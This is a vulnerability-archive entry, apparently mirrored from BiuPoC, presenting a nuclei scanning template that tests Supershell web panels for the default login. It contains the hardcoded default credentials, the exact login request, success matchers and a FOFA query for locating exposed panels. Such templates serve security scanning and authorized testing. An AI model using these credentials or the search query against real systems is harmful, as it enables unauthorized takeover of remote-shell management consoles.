---
title: 'supershell-default-login: Supershell - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Supershell
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/supershell-default-login.yaml
biupoc_url: https://poc.biu.life/ti/N4nMbYkIo9RPeMCyhh6k_qKVe8GTBf9yttywfTHF5Lmu6KLA1iXQGkXCtE_ZbaV8oDhZfvciIsHa6NrHXdk
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/supershell-default-login.yaml
- https://s4e.io/tools/supershell-default-login-scanner
- https://github.com/tdragon6/Supershell/blob/main/README_EN.md
---

# supershell-default-login: Supershell - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N4nMbYkIo9RPeMCyhh6k_qKVe8GTBf9yttywfTHF5Lmu6KLA1iXQGkXCtE_ZbaV8oDhZfvciIsHa6NrHXdk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Supershell
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Supershell is a WEB management platform that integrates the reverse_ssh service.

## PoC

```yaml
id: supershell-default-login

info:
  name: Supershell - Default Login
  author: SleepingBag945
  severity: high
  description: |
    Supershell is a WEB management platform that integrates the reverse_ssh service.
  reference:
    - https://github.com/tdragon6/Supershell
    - https://www.ctfiot.com/129689.html
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="supershell"
  tags: supershell,default-login,vuln

http:
  - raw:
      - |
        POST /supershell/login/auth HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - tdragon6
      password:
        - tdragon6
    host-redirects: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200 && !contains(body_1,"result\":\"failed")'
          - 'contains(header_1,"token=ey") && contains(body_1,"{\"result\":\"success")'
        condition: and
# digest: 4b0a00483046022100aeb86e5abdf1cc80bd039c6529ee5188a7aebf7a3f7cdca3d0c004d279a6a403022100ad02a1e4ff8bcd4ce60d178162951442ff72c30ff780d173ccc4c512f920f23f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_supershell-default-login-supershell-default-login.yaml`](../../pocs/2025/2025_supershell-default-login-supershell-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/supershell-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/supershell-default-login.yaml
- https://s4e.io/tools/supershell-default-login-scanner
- https://github.com/tdragon6/Supershell/blob/main/README_EN.md
